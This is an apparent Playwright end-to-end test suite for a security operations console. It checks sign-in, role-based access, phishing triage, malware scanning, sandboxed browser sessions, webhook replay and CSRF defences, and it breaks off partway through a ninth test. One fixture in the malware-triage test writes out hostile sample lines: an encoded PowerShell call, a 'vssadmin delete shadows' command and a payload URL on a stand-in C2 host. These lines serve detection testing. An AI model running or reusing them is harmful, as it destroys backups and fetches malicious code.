import { readFileSync } from 'node:fs';
import * as crypto from 'node:crypto';
import * as path from 'node:path';
import { expect, request as playwrightRequest, test, type Page, type Route } from '@playwright/test';
import {
  computeSentinelSignature,
  E2E_BASE_URL,
  E2E_SENTINEL_HMAC_SECRET,
  ENTRA_GROUPS,
  loginViaSamlPost
} from '../helpers/samlHelper';

interface CspViolation {
  violatedDirective: string;
  blockedURI: string;
}

type Workspace = 'overviewView' | 'casesCard' | 'analystFormsGrid' | 'cyberbroCard' | 'chambersCard' | 'reportsCard' | 'auditCard' | 'rbacCard' | 'systemCard';

const openWorkspace = async (page: Page, section: Workspace) => {
  await page.locator(`.rail-link[data-nav-target="${section}"]`).click();
  await expect(page.locator(`#${section}`)).toBeVisible();
};

const signOut = async (page: Page) => {
  await page.getByTestId('auth-pill').click();
  await page.getByTestId('logout-btn').click();
};

const expectRoles = async (page: Page, ...roles: string[]) => {
  await page.getByTestId('auth-pill').click();
  for (const role of roles) await expect(page.locator('#popoverRoles')).toContainText(role);
  await page.keyboard.press('Escape');
};

test.describe('NineLives Cyber SOAR — Full Enterprise E2E Browser Journeys', () => {
  test('Journey 1 — Zero-Leak Unauthenticated Gate', async ({ page }) => {
    const consoleErrors: string[] = [];
    const pageErrors: string[] = [];

    await page.addInitScript(() => {
      const target = window as unknown as { __nlCspViolations?: CspViolation[] };
      target.__nlCspViolations = [];
      document.addEventListener('securitypolicyviolation', (event) => {
        target.__nlCspViolations?.push({
          violatedDirective: event.violatedDirective,
          blockedURI: event.blockedURI
        });
      });
    });

    page.on('console', (msg) => {
      if (msg.type() === 'error') {
        consoleErrors.push(msg.text());
      }
    });
    page.on('pageerror', (err) => {
      pageErrors.push(err.message);
    });

    await page.goto('/');
    await page.waitForLoadState('networkidle');

    // Zero console errors, zero uncaught page errors, zero CSP violations
    const cspViolations = await page.evaluate(
      () => (window as unknown as { __nlCspViolations?: CspViolation[] }).__nlCspViolations ?? []
    );
    expect(consoleErrors, 'Expected zero browser console errors on unauthenticated load').toEqual([]);
    expect(pageErrors, 'Expected zero uncaught page errors on unauthenticated load').toEqual([]);
    expect(cspViolations, 'Expected zero Content-Security-Policy violations').toEqual([]);

    // Auth gate & Enterprise SAML CTA must be visible
    await expect(page.getByTestId('auth-gate')).toBeVisible();
    await expect(page.getByTestId('saml-login-btn')).toBeVisible();
    await expect(page.getByTestId('dev-auth-section')).toBeVisible();
    await expect(page.getByTestId('dev-email')).toBeVisible();
    await expect(page.getByTestId('dev-role')).toBeVisible();
    await expect(page.getByTestId('dev-login-btn')).toBeVisible();

    // The logo must load cleanly with naturalWidth > 0
    const logoImgs = page.locator('img.logo-mark, .auth-signin-header img');
    const logoCount = await logoImgs.count();
    expect(logoCount).toBeGreaterThan(0);

    let visibleLoadedLogos = 0;
    for (let i = 0; i < logoCount; i++) {
      const img = logoImgs.nth(i);
      if (await img.isVisible()) {
        const dimensions = await img.evaluate((node: HTMLImageElement) => ({
          complete: node.complete,
          naturalWidth: node.naturalWidth
        }));
        expect(dimensions.complete).toBe(true);
        expect(dimensions.naturalWidth).toBeGreaterThan(0);
        visibleLoadedLogos++;
      }
    }
    expect(visibleLoadedLogos).toBeGreaterThan(0);

    // Zero-leak guarantee: all SOC workspace panels & sensitive telemetry pills MUST be hidden
    const hiddenTestIds = [
      'soc-workspace',
      'triage-card',
      'sample-card',
      'chambers-card',
      'cases-card',
      'audit-card',
      'rbac-card',
      'chain-pill',
      'chamber-pill'
    ];

    for (const testId of hiddenTestIds) {
      await expect(page.getByTestId(testId), `${testId} must be hidden when unauthenticated`).not.toBeVisible();
    }

    // Direct unauthenticated API requests MUST fail closed with 401 Unauthorized
    const protectedEndpoints = [
      '/api/v1/cases',
      '/api/v1/chambers',
      '/api/v1/audit',
      '/metrics',
      '/api/v1/rbac/me',
      '/api/v1/rbac/matrix'
    ];

    for (const endpoint of protectedEndpoints) {
      const resp = await page.request.get(endpoint);
      expect(resp.status(), `Expected 401 for unauthenticated GET ${endpoint}`).toBe(401);
    }
  });

  test('Journey 2 — Real Enterprise SAML 2.0 SSO Browser Sign-In & Fail-Closed Unmapped User Rejection', async ({
    page
  }) => {
    // 1. Submit real RSA-SHA256 XMLDSig signed SAML Response with NO mapped Entra ID groups or app roles
    const rejected = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'unmapped.contractor@contoso.com',
      displayName: 'Unmapped Contractor',
      entraGroupGuids: [],
      entraAppRoles: []
    });

    expect(rejected.acsStatus, 'RequireMappedRole=true must reject unmapped SAML users with 401').toBe(401);
    await expect(page.getByRole('heading', { name: 'Sign-in was refused' })).toBeVisible();
    await expect(page.getByText('This account has no NineLives role')).toBeVisible();
    await expect(page.getByRole('link', { name: 'Sign In Again' })).toHaveAttribute('href', '/saml/login');

    // Navigating to '/' must remain locked on the auth gate
    await page.goto('/');
    await page.waitForLoadState('networkidle');
    await expect(page.getByTestId('auth-gate')).toBeVisible();
    await expect(page.getByTestId('soc-workspace')).not.toBeVisible();

    // 2. Submit real RSA-SHA256 XMLDSig signed SAML Response carrying Entra ID Group GUID for SocViewer
    const accepted = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'viewer.entra@contoso.com',
      displayName: 'Entra SOC Viewer',
      entraGroupGuids: [ENTRA_GROUPS.SOC_VIEWER]
    });

    expect(accepted.acsStatus, 'Valid signed SAML Response must redirect (302) to SOC Console').toBe(302);
    await expect(page.getByTestId('auth-gate')).not.toBeVisible();
    await expect(page.getByTestId('soc-workspace')).toBeVisible();
    await expect(page.getByTestId('auth-pill')).toContainText('viewer.entra@contoso.com');
    await expectRoles(page, 'SocViewer');

    // Verify SAML session uses configured SessionTtlMinutes (not clamped to short SAML Conditions/@NotOnOrAfter)
    const cookies = await page.context().cookies();
    const sessionCookie = cookies.find((c) => c.name === 'ninelives_e2e_session' || c.name.includes('session'));
    expect(sessionCookie, 'Expected session cookie to be issued after SAML login').toBeTruthy();
    const remainingSeconds = (sessionCookie!.expires ?? 0) - Date.now() / 1000;
    expect(
      remainingSeconds,
      'SAML session cookie should reflect full SessionTtlMinutes (hours), not short assertion Conditions/@NotOnOrAfter'
    ).toBeGreaterThan(3600);
  });

  test('Journey 3 — SocViewer Role Journey (Strict Read-Only)', async ({ page }) => {
    const login = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'readonly.viewer@contoso.com',
      displayName: 'Read-Only SOC Viewer',
      entraGroupGuids: [ENTRA_GROUPS.SOC_VIEWER]
    });
    expect(login.acsStatus).toBe(302);

    // Read-only views are visible
    await expect(page.getByTestId('soc-workspace')).toBeVisible();
    await openWorkspace(page, 'casesCard');
    await openWorkspace(page, 'auditCard');
    await openWorkspace(page, 'chambersCard');
    await expect(page.getByTestId('chamber-role-hint')).toContainText('Ask a colleague with the role DetonationOperator');

    // Write / triage / export / admin UI surfaces MUST be hidden
    for (const item of ['#navItemTriage', '#navItemCyberbro', '#navItemRbac']) await expect(page.locator(item)).toBeHidden();
    for (const id of ['triage-card', 'sample-card', 'rbac-card']) await expect(page.getByTestId(id)).toHaveClass(/\bhidden\b/);

    // An address of a workspace that the role does not have leads to the overview
    await page.goto('/#rbacCard');
    await expect(page.locator('#workspaceTitle')).toHaveText('Overview');

    // Server-side RBAC enforcement: privileged API calls with valid cookie + CSRF header MUST return 403
    const csrfHeaders = {
      'X-Requested-With': 'NineLives',
      'Content-Type': 'application/json'
    };

    const createCaseResp = await page.request.post('/api/v1/cases', {
      headers: csrfHeaders,
      data: {
        title: 'Unauthorized Viewer Case',
        rawInput: 'https://phish.example/login'
      }
    });
    expect(createCaseResp.status(), 'SocViewer POST /api/v1/cases must return 403').toBe(403);

    const launchChamberResp = await page.request.post('/api/v1/chambers/launch', {
      headers: csrfHeaders,
      data: {
        caseId: 'CASE-UNAUTHORIZED',
        targetUrl: 'https://phish.example/login',
        browserProfile: 'Firefox',
        ttlMinutes: 15
      }
    });
    expect(launchChamberResp.status(), 'SocViewer POST /api/v1/chambers/launch must return 403').toBe(403);

    const exportCefResp = await page.request.get('/api/v1/audit/export/cef', {
      headers: { 'X-Requested-With': 'NineLives' }
    });
    expect(exportCefResp.status(), 'SocViewer, which auditors have, can export the ledger').toBe(200);

    const rbacMatrixResp = await page.request.get('/api/v1/rbac/matrix', {
      headers: { 'X-Requested-With': 'NineLives' }
    });
    expect(rbacMatrixResp.status(), 'SocViewer GET /api/v1/rbac/matrix must return 403').toBe(403);
  });

  test('Journey 4 — SocAnalyst Role Journey (Phishing Triage + Static Malware Analysis, NO Detonation)', async ({
    page
  }) => {
    const login = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'analyst.entra@contoso.com',
      displayName: 'Entra SOC Analyst',
      entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    expect(login.acsStatus).toBe(302);

    // SocAnalyst sees triage, static malware analysis, and CEF export, but NOT detonation launch or RBAC admin
    await expect(page.getByTestId('soc-workspace')).toBeVisible();
    await openWorkspace(page, 'auditCard');
    await expect(page.getByTestId('export-cef-btn')).toBeVisible();
    await page.locator('.rail-link[data-nav-target="overviewView"]').click();
    await page.getByRole('button', { name: 'Check Email or File' }).click();
    await expect(page.locator('#sampleFile')).toBeFocused();
    await expect(page.getByTestId('triage-card')).toBeVisible();
    await expect(page.locator('#browserProfile')).toBeHidden();
    await expect(page.getByTestId('launch-neko-wrap')).not.toBeVisible();
    await expect(page.locator('#navItemRbac')).toBeHidden();

    // 1. Fill & submit Phishing & IoC Triage form
    const caseTitle = 'E2E O365 Credential Phishing Triage';
    await page.fill('#caseTitle', caseTitle);
    await page.fill(
      '#rawInput',
      'Suspicious OAuth link hxxps://microsoft-login-verify[.]xyz/oauth?token=abc exploiting CVE-2026-1337'
    );
    await page.click('#caseForm button[type="submit"]');

    const triageOutput = page.locator('#triageOutput');
    await expect(triageOutput).toContainText('CVE-2026-1337');
    await expect(triageOutput).toContainText('microsoft-login-verify.xyz');

    const triageJson = JSON.parse((await triageOutput.textContent()) ?? '{}') as {
      caseId?: string;
      extractedIocs?: Array<{ type: string; value: string }>;
    };
    expect(triageJson.caseId).toBeTruthy();
    expect(triageJson.extractedIocs?.length ?? 0).toBeGreaterThanOrEqual(2);

    // Verify new case appears in Investigation Cases table
    await expect(page.getByTestId('cases-body')).toContainText(caseTitle);

    // 2. Upload synthetic suspicious sample via #sampleFile for Static Malware Triage
    const sampleContent = Buffer.from(
      [
        'powershell -EncodedCommand SQBFAFgA',
        'vssadmin delete shadows /all /quiet',
        'http://evil-c2.example/payload'
      ].join('\n'),
      'utf8'
    );
    const expectedSha256 = crypto.createHash('sha256').update(sampleContent).digest('hex');

    await page.setInputFiles('#sampleFile', {
      name: 'invoice.pdf.exe',
      mimeType: 'application/octet-stream',
      buffer: sampleContent
    });
    await page.click('#sampleForm button[type="submit"]');

    const sampleOutput = page.locator('#sampleOutput');
    await expect(sampleOutput).toContainText(expectedSha256);

    const sampleJson = JSON.parse((await sampleOutput.textContent()) ?? '{}') as {
      sha256?: string;
      verdict?: string;
      matchedRules?: Array<{ ruleId: string; ruleName: string }>;
    };
    expect(sampleJson.sha256).toBe(expectedSha256);
    expect(sampleJson.verdict).toBe('Malicious');
    expect(sampleJson.matchedRules?.length ?? 0).toBeGreaterThanOrEqual(2);
    const ruleIds = (sampleJson.matchedRules ?? []).map((r) => r.ruleId);
    expect(ruleIds).toContain('NL-YARA-001');
    expect(ruleIds).toContain('NL-YARA-006');
    expect(ruleIds).toContain('NL-YARA-010');

    // An archive opens with the password that the analyst enters, which is not kept anywhere
    await page.setInputFiles('#sampleFile', path.resolve(__dirname, '../../NineLives.Tests/Samples/protected-7z.7z'));
    await page.fill('#samplePassword', 'Garden#7');
    await page.click('#sampleForm button[type="submit"]');
    await expect(sampleOutput).toContainText('invoice.txt');
    await expect(sampleOutput).toContainText('opened with the one that was entered');
    await expect(sampleOutput).not.toContainText('Garden#7');
    await expect(page.locator('#samplePassword')).toHaveValue('');

    // 3. Verify SocAnalyst is strictly blocked from launching detonation chambers (403 Forbidden)
    const launchResp = await page.request.post('/api/v1/chambers/launch', {
      headers: {
        'X-Requested-With': 'NineLives',
        'Content-Type': 'application/json'
      },
      data: {
        caseId: triageJson.caseId ?? 'CASE-FORBIDDEN',
        targetUrl: 'https://microsoft-login-verify.xyz/oauth?token=abc',
        browserProfile: 'Firefox',
        ttlMinutes: 15
      }
    });
    expect(launchResp.status(), 'SocAnalyst POST /api/v1/chambers/launch must return 403').toBe(403);
  });

  test('Journey 5 — DetonationOperator Role Journey (Entra App Role -> Launch Neko Chamber -> Authorize -> Burn Life)', async ({
    page
  }) => {
    // Sign in using Entra ID App Role claim (NineLives.DetonationOperator) rather than a Group GUID
    const login = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'detonator.entra@contoso.com',
      displayName: 'Entra Detonation Operator',
      entraGroupGuids: [],
      entraAppRoles: ['NineLives.DetonationOperator']
    });
    expect(login.acsStatus).toBe(302);

    await expect(page.getByTestId('soc-workspace')).toBeVisible();
    await expectRoles(page, 'DetonationOperator');
    await expect(page.locator('#navItemRbac')).toBeHidden();
    await openWorkspace(page, 'chambersCard');

    // One click for a browser without a case
    const quickLaunch = page.waitForResponse((r) => r.url().endsWith('/api/v1/chambers/launch'));
    await page.getByTestId('kasm-launcher-shelf').getByRole('button', { name: 'Launch Firefox' }).click();
    const quick = await quickLaunch;
    expect(quick.status()).toBe(201);
    const { chamberId: quickChamber } = (await quick.json()) as { chamberId: string };
    await expect(page.locator('#toastRegion')).toContainText(`chamber ${quickChamber} is ready`);
    await page.request.post(`/api/v1/chambers/${quickChamber}/burn`, { headers: { 'X-Requested-With': 'NineLives' }, data: { reason: 'Done' } });

    // A chamber never opens an address inside a network. The case is stored all the same, and can be opened from here.
    await openWorkspace(page, 'analystFormsGrid');
    await page.fill('#caseTitle', 'E2E Refused Detonation');
    await page.fill('#targetUrl', 'http://10.1.1.1/a');
    await page.check('#launchNeko');
    await page.click('#caseForm button[type="submit"]');
    await expect(page.locator('#triageSummaryCard')).toContainText('The case is stored, but its chamber was not launched');
    await page.locator('#triageSummaryCard').getByRole('button', { name: 'Open Case' }).click();
    await expect(page.locator('#caseDetailDrawer')).toContainText('E2E Refused Detonation');

    // From a link in a case to an isolated browser. The form is filled in, and the analyst still decides.
    await page.getByTestId('drawer-tab-indicators').click();
    await page.getByTestId('ioc-row').filter({ hasText: 'hxxp://10' }).getByTestId('open-isolated-btn').click();
    await expect(page.locator('#caseDetailDrawer')).not.toBeVisible();
    await expect(page.locator('#standaloneTargetUrl')).toHaveValue('hxxp://10[.]1[.]1[.]1/a');
    await expect(page.locator('#standaloneCaseId')).toHaveValue(/^CASE-/);
    await expect(page.locator('#standaloneLaunchBtn')).toBeFocused();

    // The next launch is not for that case any more
    await page.click('#cancelStandaloneChamberBtn');
    await page.click('#toggleLaunchChamberBtn');
    await expect(page.locator('#standaloneCaseId')).toHaveValue('');
    await expect(page.locator('#standaloneTargetUrl')).toHaveValue('');
    await page.click('#cancelStandaloneChamberBtn');

    // 1. Submit triage case with Launch Neko Chamber checked (Firefox, 15m TTL)
    // Use a public IP literal with pre-flight phishing probe unchecked so SsrfGuard validates
    // deterministically with zero external DNS or network dependency in CI.
    await openWorkspace(page, 'analystFormsGrid');
    await page.fill('#caseTitle', 'E2E Ephemeral Neko Detonation');
    await page.fill('#targetUrl', 'https://93.184.216.34/verify');
    await page.fill('#rawInput', 'Detonating credential lure at https://93.184.216.34/verify (CVE-2026-4242)');
    await page.uncheck('#runPhishing');
    await page.check('#launchNeko');
    await page.selectOption('#browserProfile', 'Firefox');
    await page.fill('#chamberTtl', '15');
    await page.click('#caseForm button[type="submit"]');

    const triageOutput = page.locator('#triageOutput');
    // The answer to the refused detonation is still there
    await expect(triageOutput).toContainText('E2E Ephemeral Neko Detonation');

    const triageJson = JSON.parse((await triageOutput.textContent()) ?? '{}') as {
      chambers?: Array<{ chamberId: string; status: string }>;
    };
    const chamberId = triageJson.chambers?.[0]?.chamberId;
    expect(chamberId, 'Expected a newly provisioned chamberId in triage response').toBeTruthy();

    // 2. Verify new chamber row appears in chambers-body with Running status, Open Chamber, and Burn Life buttons
    const chamberRow = page.getByTestId('chambers-body').locator('tr', { hasText: chamberId! });
    await openWorkspace(page, 'chambersCard');
    await expect(chamberRow).toBeVisible();
    await expect(chamberRow).toContainText('Running');
    await expect(chamberRow.getByTestId('open-chamber-btn')).toBeVisible();
    await expect(chamberRow.getByTestId('burn-chamber-btn')).toBeVisible();

    // 3. Mint short-lived AES-256-GCM chamber access token and test /authorize both unauthenticated & with token
    const tokenResp = await page.request.post(`/api/v1/chambers/${encodeURIComponent(chamberId!)}/token`, {
      headers: {
        'X-Requested-With': 'NineLives',
        'Content-Type': 'application/json'
      }
    });
    expect(tokenResp.status()).toBe(200);
    const tokenBody = (await tokenResp.json()) as { ephemeralToken: string; chamberId: string };
    expect(tokenBody.ephemeralToken).toBeTruthy();

    // Use a completely isolated, unauthenticated APIRequestContext (no session cookie!)
    const anonRequest = await playwrightRequest.newContext({ baseURL: E2E_BASE_URL });
    try {
      const unauthAuthorize = await anonRequest.get(`/api/v1/chambers/${encodeURIComponent(chamberId!)}/authorize`);
      expect(
        unauthAuthorize.status(),
        'Unauthenticated chamber /authorize without token or cookie must return 401'
      ).toBe(401);

      const tokenAuthorize = await anonRequest.get(
        `/api/v1/chambers/${encodeURIComponent(chamberId!)}/authorize?token=${encodeURIComponent(tokenBody.ephemeralToken)}`
      );
      expect(tokenAuthorize.status(), 'Chamber /authorize with valid ephemeral token must return 200').toBe(200);
      const authJson = (await tokenAuthorize.json()) as { status?: string; chamberId?: string };
      expect(authJson.status).toBe('authorized');
      expect(authJson.chamberId).toBe(chamberId);
    } finally {
      await anonRequest.dispose();
    }

    // 4. Burn the chamber life via UI button and verify status transitions to Burned & audit ledger records it
    await chamberRow.getByTestId('burn-chamber-btn').click();
    await expect(chamberRow).toContainText('Burned');
    await expect(chamberRow.getByTestId('burn-chamber-btn')).toHaveCount(0);

    const auditBody = page.getByTestId('audit-body');
    await expect(auditBody).toContainText('chamber.burn');
    await expect(auditBody).toContainText(chamberId!);
  });

  test('Journey 6 — PlatformAdmin Role Journey (Entra Multi-Group Union, RBAC Matrix, Audit Verify, CEF Export & Sign Out Lockout)', async ({
    page
  }) => {
    // Sign in with BOTH SocAnalyst AND PlatformAdmin Entra ID Group GUIDs (union role resolution)
    const login = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'admin.entra@contoso.com',
      displayName: 'Entra Platform Admin',
      entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST, ENTRA_GROUPS.PLATFORM_ADMIN]
    });
    expect(login.acsStatus).toBe(302);

    await expect(page.getByTestId('soc-workspace')).toBeVisible();
    await expect(page.getByTestId('auth-pill')).toContainText('admin.entra@contoso.com');
    await expectRoles(page, 'SocAnalyst', 'PlatformAdmin');

    // RBAC Governance Matrix must be visible with all 5 NineLives roles, Entra App Role values & mapped groups summary
    await openWorkspace(page, 'rbacCard');
    const rbacMatrix = page.locator('.matrix-table');
    await expect(rbacMatrix).toBeVisible();

    for (const role of ['SocViewer', 'SocAnalyst', 'DetonationOperator', 'SoarAutomation', 'PlatformAdmin']) {
      await expect(rbacMatrix, `RBAC matrix must list role ${role}`).toContainText(role);
      await expect(rbacMatrix, `RBAC matrix must list Entra App Role NineLives.${role}`).toContainText(
        `NineLives.${role}`
      );
    }

    await expect(page.locator('#rbacMetaSummary')).toContainText('People without a role cannot sign in.');
    await expect(page.locator('#rbacMetaSummary')).toContainText('So do 4 groups of Entra ID.');
    await expect(page.getByTestId('groups-body')).toContainText(`${ENTRA_GROUPS.SOC_ANALYST}SocAnalyst`);

    // Somebody has left the company, and their browser is signed out at once
    const leaver = await page.context().browser()!.newContext({ baseURL: E2E_BASE_URL });
    const theirs = await leaver.newPage();
    await loginViaSamlPost(theirs, E2E_BASE_URL, { email: 'leaver@contoso.com', displayName: 'Lee Aver', entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST] });
    await expect(theirs.getByTestId('soc-workspace')).toBeVisible();
    await page.click('#refreshAllBtn');
    const row = page.getByTestId('sessions-body').locator('tr', { hasText: 'leaver@contoso.com' });
    await expect(row).toContainText('Lee Aver');
    await expect(row).toContainText('SocAnalyst');
    await row.getByRole('button', { name: 'End Sessions' }).click();
    await expect(page.getByTestId('sessions-body')).toContainText('leaver@contoso.com is signed out everywhere at once');
    await page.getByRole('button', { name: 'End the Session' }).click();
    await expect(page.locator('#toastRegion')).toContainText('leaver@contoso.com is signed out.');
    await expect(row).toHaveCount(0);
    expect((await theirs.request.get('/api/v1/cases/queue')).status()).toBe(401);
    await leaver.close();

    const matrixResp = await page.request.get('/api/v1/rbac/matrix', {
      headers: { 'X-Requested-With': 'NineLives' }
    });
    expect(matrixResp.status()).toBe(200);
    const matrixJson = (await matrixResp.json()) as {
      requireMappedRole?: boolean;
      groupToRoleMap?: Record<string, string>;
      roles?: Array<{ role: string }>;
    };
    expect(matrixJson.requireMappedRole).toBe(true);
    expect(matrixJson.roles?.length).toBe(5);
    expect(matrixJson.groupToRoleMap?.[ENTRA_GROUPS.SOC_VIEWER]).toBe('SocViewer');
    expect(matrixJson.groupToRoleMap?.[ENTRA_GROUPS.SOC_ANALYST]).toBe('SocAnalyst');
    expect(matrixJson.groupToRoleMap?.[ENTRA_GROUPS.DETONATION_OPERATOR]).toBe('DetonationOperator');
    expect(matrixJson.groupToRoleMap?.[ENTRA_GROUPS.PLATFORM_ADMIN]).toBe('PlatformAdmin');

    // A file that somebody has uploaded by mistake is deleted, and the ledger says why
    const mistake = await (await page.request.post('/api/v1/cases', { headers: { 'X-Requested-With': 'NineLives' }, data: { title: 'Uploaded by mistake', rawInput: 'https://mistake.example/', runCyberbro: false, runPhishingInspection: false } })).json();
    await page.goto(`/cases/${mistake.caseId}`);
    await page.getByTestId('delete-case-btn').click();
    await page.getByTestId('delete-case-form').getByLabel('Reason').fill('Wrong file, asked by the sender');
    await page.getByTestId('delete-case-form').getByRole('button', { name: 'Delete for Good' }).click();
    await expect(page.locator('#toastRegion')).toContainText(`${mistake.caseId} is deleted.`);
    await expect(page.locator('#caseDetailDrawer')).not.toBeVisible();
    expect((await page.request.get(`/api/v1/cases/${mistake.caseId}`)).status()).toBe(404);

    // Does everything work, and what is set?
    await openWorkspace(page, 'systemCard');
    await expect(page.getByTestId('connections-body').locator('tr', { hasText: 'Cyberbro' })).toContainText('Off');
    await expect(page.getByTestId('settings-body')).toContainText('Closed casesKept for ever');
    await page.getByRole('button', { name: 'Check Connections' }).click();
    await expect(page.locator('#toastRegion')).toContainText(/connection|No service/);

    // Click Verify Chain and confirm chain-pill displays Verified
    await openWorkspace(page, 'auditCard');
    await page.getByTestId('verify-audit-btn').click();
    await expect(page.locator('#auditHealthNote')).toContainText(/All \d+ entries are intact/);
    await expect(page.getByTestId('chain-pill')).toBeHidden();

    // Verify CEF audit export returns 200 with ArcSight/Sentinel CEF v0 header
    const cefResp = await page.request.get('/api/v1/audit/export/cef', {
      headers: { 'X-Requested-With': 'NineLives' }
    });
    expect(cefResp.status()).toBe(200);
    const cefText = await cefResp.text();
    expect(cefText).toContain('CEF:0|NineLives|CyberSOAR|1.0|');

    // The button saves the whole ledger as a file
    const [file] = await Promise.all([page.waitForEvent('download'), page.getByTestId('export-cef-btn').click()]);
    expect(file.suggestedFilename()).toMatch(/^ninelives-audit-\d{8}-\d{6}\.cef$/);

    // Sign Out must immediately lock out the UI and invalidate API access
    await signOut(page);
    await expect(page.getByTestId('soc-workspace')).not.toBeVisible();
    await expect(page.getByTestId('auth-gate')).toBeVisible();

    // The identity provider still knows the user, so the console offers to sign out there as well
    await expect(page.getByTestId('provider-signout')).toBeVisible();
    await expect(page.getByRole('link', { name: 'Sign Out There Too' })).toHaveAttribute('href', /^https:\/\/[^/]+\/.*SAMLRequest=/);

    const postLogoutCasesResp = await page.request.get('/api/v1/cases');
    expect(postLogoutCasesResp.status(), 'GET /api/v1/cases after Sign Out must return 401').toBe(401);
  });

  test('Journey 7 — Microsoft Sentinel SOAR HMAC Webhook (Ingest + Replay Defense TM-05) & CSRF Defense (TM-04)', async ({
    page
  }) => {
    const incidentTitle = 'Sentinel E2E Logic App Phishing Incident';
    const webhookPayload = JSON.stringify({
      incidentId: `sentinel-e2e-${crypto.randomBytes(6).toString('hex')}`,
      incidentNumber: 9042,
      title: incidentTitle,
      description: 'Automated Sentinel playbook alert for suspicious OAuth phishing domain.',
      severity: 'High',
      subscriptionId: '00000000-0000-0000-0000-000000000001',
      resourceGroupName: 'rg-soc-prod',
      workspaceName: 'law-sentinel-prod',
      entities: [
        {
          kind: 'Url',
          value: 'hxxps://entra-mfa-reset[.]xyz/verify'
        }
      ],
      autoLaunchDetonation: false,
      browserProfile: 'Firefox',
      writeBackToSentinel: false
    });

    const timestamp = String(Math.floor(Date.now() / 1000));
    const signature = computeSentinelSignature(webhookPayload, timestamp, E2E_SENTINEL_HMAC_SECRET);

    const webhookHeaders = {
      'Content-Type': 'application/json',
      'X-NineLives-Timestamp': timestamp,
      'X-NineLives-Signature': signature
    };

    // 1. Send valid HMAC-SHA256 signed Sentinel incident webhook -> 200 OK
    const ingestResp = await page.request.post('/api/v1/sentinel/incidents/ingest', {
      headers: webhookHeaders,
      data: webhookPayload
    });
    expect(ingestResp.status(), 'Valid Sentinel HMAC webhook must return 200').toBe(200);
    const ingestJson = (await ingestResp.json()) as {
      case?: { caseId: string; title: string; source: string };
    };
    expect(ingestJson.case?.caseId).toBeTruthy();
    expect(ingestJson.case?.source).toBe('MicrosoftSentinel');

    // 2. TM-05 Replay Defense: re-sending the exact same signed payload & timestamp MUST return 401
    const replayResp = await page.request.post('/api/v1/sentinel/incidents/ingest', {
      headers: webhookHeaders,
      data: webhookPayload
    });
    expect(replayResp.status(), 'Replayed Sentinel HMAC webhook must be rejected with 401 (TM-05)').toBe(401);

    // 3. Sign in via SAML and verify the ingested Sentinel incident appears in the live SOC Console UI
    const login = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'soar.analyst@contoso.com',
      displayName: 'SOAR Analyst',
      entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    expect(login.acsStatus).toBe(302);
    await expect(page.getByTestId('soc-workspace')).toBeVisible();
    await expect(page.getByTestId('cases-body')).toContainText(incidentTitle);
    await expect(page.getByTestId('cases-body')).toContainText('Microsoft Sentinel');

    // 4. TM-04 CSRF Defense: cookie-authenticated POST without X-Requested-With and with cross-origin Origin MUST return 403
    const csrfResp = await page.request.post('/api/v1/cases', {
      headers: {
        'Content-Type': 'application/json',
        Origin: 'https://evil.example',
        'Sec-Fetch-Site': 'cross-site'
      },
      data: {
        title: 'Cross-Origin CSRF Forgery Attempt',
        rawInput: 'https://evil.example/csrf'
      }
    });
    expect(csrfResp.status(), 'Cross-origin cookie-authenticated POST without X-Requested-With must return 403 (TM-04)').toBe(403);
    const csrfBody = (await csrfResp.json()) as { error?: string };
    expect(csrfBody.error).toBe('CsrfValidationFailed');
  });

  test('Journey 8 — Responsive Layout Integrity (320px–1280px) & Tactical Side-Rail Navigation', async ({
    page
  }) => {
    const viewports = [
      { width: 320, height: 700 },
      { width: 375, height: 812 },
      { width: 414, height: 896 },
      { width: 768, height: 1024 },
      { width: 1280, height: 800 }
    ];

    // 1. Verify unauthenticated Auth Gate has zero horizontal overflow at every Hallmark width
    await page.goto('/');
    await expect(page.getByTestId('auth-gate')).toBeVisible();

    for (const vp of viewports) {
      await page.setViewportSize(vp);
      const overflow = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
      expect(overflow, `Auth gate must not horizontally overflow at ${vp.width}px`).toBeLessThanOrEqual(0);
    }

    // 2. Authenticate as PlatformAdmin and verify authenticated Workbench & side-rail at every Hallmark width
    await page.setViewportSize({ width: 1440, height: 900 });
    const login = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'ux.admin@contoso.com',
      displayName: 'UX Admin',
      entraGroupGuids: [ENTRA_GROUPS.PLATFORM_ADMIN]
    });
    expect(login.acsStatus).toBe(302);
    await expect(page.getByTestId('soc-workspace')).toBeVisible();

    // Side-rail navigation activates target link cleanly
    const auditNavLink = page.locator('.rail-link[data-nav-target="auditCard"]');
    await auditNavLink.click();
    await expect(auditNavLink).toHaveClass(/is-active/);

    for (const vp of viewports) {
      await page.setViewportSize(vp);
      const overflow = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
      expect(overflow, `SOC Workbench must not horizontally overflow at ${vp.width}px`).toBeLessThanOrEqual(0);
    }

    // The ledger fits its frame, too, with long names and an open entry. At the edges of the card layout, the outcome was cut off.
    await page.setViewportSize({ width: 1440, height: 900 });
    const auditBody = page.getByTestId('audit-body');
    await auditBody.locator('tr').first().click();
    await expect(auditBody).toContainText('Previous hash');
    await auditBody.locator('.cell-main').evaluateAll((cells) => cells.forEach((cell) => { cell.textContent = 'a-very-long-name-of-somebody@a-very-long-name-of-a-company.example'; }));
    for (const width of [320, 390, 768, 976, 980, 1023, 1025, 1248, 1252, 1280, 1366, 1440, 1536, 1920]) {
      await page.setViewportSize({ width, height: 900 });
      const hidden = await page.locator('#auditCard .table-wrap').evaluate((frame) => frame.scrollWidth - frame.clientWidth);
      expect(hidden, `The ledger must fit its frame at ${width}px`).toBeLessThanOrEqual(1);
    }
  });

  test('Journey 9 — Interactive Guided Demo & RBAC-Gated Live Threat Intel Preview', async ({
    page
  }) => {
    // 1. Unauthenticated /cyberbro must return 401
    const unauthCyberbro = await page.request.get('/cyberbro');
    expect(unauthCyberbro.status(), 'Unauthenticated /cyberbro must return 401').toBe(401);

